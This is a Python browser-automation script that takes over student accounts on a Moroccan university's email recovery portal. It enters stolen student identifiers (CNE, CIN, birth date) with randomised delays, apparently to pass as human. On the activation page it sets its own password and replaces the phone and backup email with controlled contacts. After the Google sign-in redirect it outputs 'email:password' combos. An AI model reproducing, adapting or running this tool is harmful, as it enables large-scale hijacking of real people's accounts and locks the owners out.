"""
UAE RECUPMAIL ENGINE — Per-Field Delay (15-20s Whole Value) + p.well Activation Scan + Google Redirection Guard
"""

import re
import time
import random
from integrations.pass_manager import PassManager
from integrations.contact_manager import ContactManager


class LoginState:
    LOGIN_OK = "login_ok"
    LOGIN_ERROR = "login_error"
    UNKNOWN = "unknown"


class UAEEngine:
    def __init__(self):
        self.pass_manager = PassManager()
        self.contact_manager = ContactManager()

    def _fill_field_with_delay(self, page, locator, text, min_delay_s, max_delay_s, char_delay_ms=120, timeout=15000):
        locator.wait_for(state="attached", timeout=timeout)
        locator.scroll_into_view_if_needed(timeout=timeout)
        locator.click(force=True, timeout=timeout)
        locator.fill("", timeout=timeout)
        field_delay_ms = int(random.uniform(min_delay_s, max_delay_s) * 1000)
        page.wait_for_timeout(field_delay_ms)
        locator.press_sequentially(str(text), delay=char_delay_ms)

    def run_workflow(self, page, arg1, arg2, arg3="", arg4=""):
        cne = str(arg1).strip()
        cin = str(arg2).strip()
        dob = str(arg3).strip()

        result_data = {
            "cne": cne,
            "dob": dob,
            "status": LoginState.LOGIN_ERROR,
            "extracted_email": None,
            "detail": "Initialized",
        }

        try:
            # 1. استقرار الصفحة الأولى
            try:
                page.wait_for_load_state("domcontentloaded", timeout=25000)
            except Exception:
                pass
            page.wait_for_timeout(800)

            # 2. تعبئة CNE كامل بـ delay 15-20s + 10s، ثم CIN كامل بـ delay 10-20s + 10s، ثم birthDate كامل بـ delay 10-20s + 10s
            try:
                self._fill_field_with_delay(page, page.locator("input#CNE").first, cne, 15.0, 20.0, char_delay_ms=120)
                page.wait_for_timeout(10000)

                self._fill_field_with_delay(page, page.locator("input#CIN").first, cin, 10.0, 20.0, char_delay_ms=120)
                page.wait_for_timeout(10000)

                clean_dob = re.sub(r"[^0-9]", "", dob)
                if len(clean_dob) == 8:
                    formatted_dob = f"{clean_dob[:2]}/{clean_dob[2:4]}/{clean_dob[4:]}"
                else:
                    formatted_dob = dob

                self._fill_field_with_delay(page, page.locator("input#birthDate").first, formatted_dob, 10.0, 20.0, char_delay_ms=120)
                page.wait_for_timeout(10000)
            except Exception as e:
                result_data["status"] = LoginState.LOGIN_ERROR
                result_data["detail"] = f"Failed: Input filling error - {str(e).splitlines()[0]}"
                return result_data

            # 3. اختيار المؤسسة عشوائياً ثم انتظار 16 ثانية
            try:
                select_elem = page.locator("select#etablissement").first
                if select_elem.count() > 0:
                    options = select_elem.locator("option").all_inner_texts()
                    valid_options = [
                        opt.strip()
                        for opt in options
                        if opt.strip() and "choisissez" not in opt.lower()
                    ]
                    if valid_options:
                        chosen_etab = random.choice(valid_options)
                        select_elem.select_option(label=chosen_etab)
                        page.wait_for_timeout(350)
                        page.keyboard.press("Enter")
            except Exception:
                pass

            page.wait_for_timeout(16000)

            # 4. النقر على زر الاسترجاع
            btn_clicked = False
            for btn_sel in [
                'button:has-text("Récupérer mon compte")',
                'button[type="submit"]',
                ".btn-primary",
            ]:
                try:
                    btn = page.locator(btn_sel).first
                    if btn.count() > 0 and btn.is_visible():
                        btn.scroll_into_view_if_needed()
                        btn.click(force=True)
                        btn_clicked = True
                        break
                except Exception:
                    continue

            if not btn_clicked:
                try:
                    page.locator("button").filter(
                        has_text=re.compile(r"récupérer|recuperer", re.I)
                    ).first.click(force=True)
                except Exception:
                    pass

            # 5. انتظار استجابة الـ AJAX وفحص الحالة بدقة عبر p.well أولاً
            page.wait_for_timeout(3000)

            page_state = "pending"
            for _ in range(10):
                page_state = page.evaluate(
                    """() => {
                        const isVisible = (el) => {
                            if (!el) return false;
                            const style = window.getComputedStyle(el);
                            if (style.display === 'none' || style.visibility === 'hidden' || parseFloat(style.opacity) === 0) {
                                return false;
                            }
                            const rect = el.getBoundingClientRect();
                            return rect.width > 0 && rect.height > 0 && el.innerText.trim().length > 0;
                        };

                        // أولاً: خطأ ظاهر في الصفحة الأولى
                        const errDiv = document.querySelector('div.alert.alert-danger');
                        if (isVisible(errDiv)) {
                            return "page1_error";
                        }

                        // ثانياً: صفحة التفعيل تعتمد على p.well مع وجود حقول التفعيل
                        const wellP = document.querySelector('p.well');
                        const passInput = document.querySelector('input#new_password');
                        if (wellP && (passInput || document.body.innerText.toLowerCase().includes("changer le mot de passe"))) {
                            return "activation_page";
                        }

                        // ثالثاً: الباسورد متبدل من قبل فقط إذا كانت alert-info ظاهرة فعلاً وليست في صفحة التفعيل
                        const infoDiv = document.querySelector('div.alert.alert-info');
                        if (isVisible(infoDiv) && !wellP) {
                            const infoTxt = infoDiv.innerText.toLowerCase();
                            if (infoTxt.includes("modifié") || infoTxt.includes("déjà") || infoTxt.includes("précédemment")) {
                                return "password_modified";
                            }
                        }

                        const bodyText = document.body.innerText.toLowerCase();
                        const errKeywords = [
                            "veuillez vérifier l'exactitude",
                            "aucun étudiant trouvé",
                            "email académique non généré",
                            "aucune inscription trouvée"
                        ];
                        for (const kw of errKeywords) {
                            if (bodyText.includes(kw)) return "page1_error";
                        }

                        return "pending";
                    }"""
                )
                if page_state != "pending":
                    break
                page.wait_for_timeout(500)

            if page_state == "page1_error":
                result_data["status"] = LoginState.LOGIN_ERROR
                result_data["detail"] = "Failed: Incorrect student data (Page 1 Error)"
                return result_data

            if page_state == "password_modified":
                result_data["status"] = LoginState.LOGIN_ERROR
                result_data["detail"] = "Failed: Password already modified"
                return result_data

            if page_state == "activation_page":
                extracted_email = page.evaluate(
                    """() => {
                        const hiddenEmail = document.querySelector('input[name="email"]');
                        if (hiddenEmail && hiddenEmail.value) return hiddenEmail.value.trim().toLowerCase();
                        const match = document.body.innerText.match(/[\\w\\.-]+@(?:[\\w-]+\\.)*etu\\.uae\\.ac\\.ma/i);
                        return match ? match[0].toLowerCase() : null;
                    }"""
                )

                if not extracted_email or "uae.ac.ma" not in extracted_email:
                    result_data["status"] = LoginState.LOGIN_ERROR
                    result_data["detail"] = "Failed: Student academic email extraction failed"
                    return result_data

                target_password = self.pass_manager.get_password()
                mobile_phone, secondary_email = self.contact_manager.get_contact()

                try:
                    self._fill_field_with_delay(page, page.locator("input#new_password").first, target_password, 0.2, 0.4, char_delay_ms=110)
                    page.wait_for_timeout(300)
                    self._fill_field_with_delay(page, page.locator("input#password_check").first, target_password, 0.2, 0.4, char_delay_ms=110)
                    page.wait_for_timeout(400)
                except Exception as e:
                    result_data["status"] = LoginState.UNKNOWN
                    result_data["detail"] = f"Failed: Password fields fill error - {str(e).splitlines()[0]}"
                    return result_data

                try:
                    self._fill_field_with_delay(page, page.locator("input#phone").first, mobile_phone, 0.2, 0.4, char_delay_ms=110)
                    page.wait_for_timeout(350)
                    self._fill_field_with_delay(page, page.locator("input#email_perso").first, secondary_email, 0.2, 0.4, char_delay_ms=110)
                    page.wait_for_timeout(500)
                except Exception as e:
                    result_data["status"] = LoginState.UNKNOWN
                    result_data["detail"] = f"Failed: Contact fields fill error - {str(e).splitlines()[0]}"
                    return result_data

                chg_clicked = False
                for chg_sel in [
                    "button#set_password",
                    'button:has-text("Changer le mot de passe")',
                    'button[type="submit"]',
                ]:
                    try:
                        b = page.locator(chg_sel).first
                        if b.count() > 0:
                            b.scroll_into_view_if_needed()
                            b.click(force=True)
                            chg_clicked = True
                            break
                    except Exception:
                        continue

                if not chg_clicked:
                    result_data["status"] = LoginState.UNKNOWN
                    result_data["detail"] = "Failed: Could not click change password button"
                    return result_data

                redirection_success = False
                try:
                    page.wait_for_url(
                        lambda url: "accounts.google.com" in url or "google.com" in url or "mail.google.com" in url,
                        timeout=25000,
                    )
                    redirection_success = True
                except Exception:
                    try:
                        page.wait_for_load_state("networkidle", timeout=8000)
                        current_url = page.url.lower()
                        if "google" in current_url or "gmail" in current_url:
                            redirection_success = True
                        else:
                            body_final = page.evaluate("() => document.body.innerText.toLowerCase()")
                            if (
                                "sign in" in body_final
                                or "connexion" in body_final
                                or "choisir un compte" in body_final
                            ):
                                redirection_success = True
                    except Exception:
                        pass

                if redirection_success:
                    final_combo = f"{extracted_email}:{target_password}"
                    result_data["status"] = LoginState.LOGIN_OK
                    result_data["extracted_email"] = final_combo
                    result_data["detail"] = final_combo
                    return result_data

                result_data["status"] = LoginState.UNKNOWN
                result_data["detail"] = "Failed: Redirection to Google/Gmail sign-in page timed out"
                return result_data

            result_data["status"] = LoginState.LOGIN_ERROR
            result_data["detail"] = "Failed: Unknown response state after scan"

        except Exception as e:
            result_data["status"] = LoginState.UNKNOWN
            result_data["detail"] = f"Failed: Exception - {type(e).__name__}: {str(e).splitlines()[0]}"

        return result_data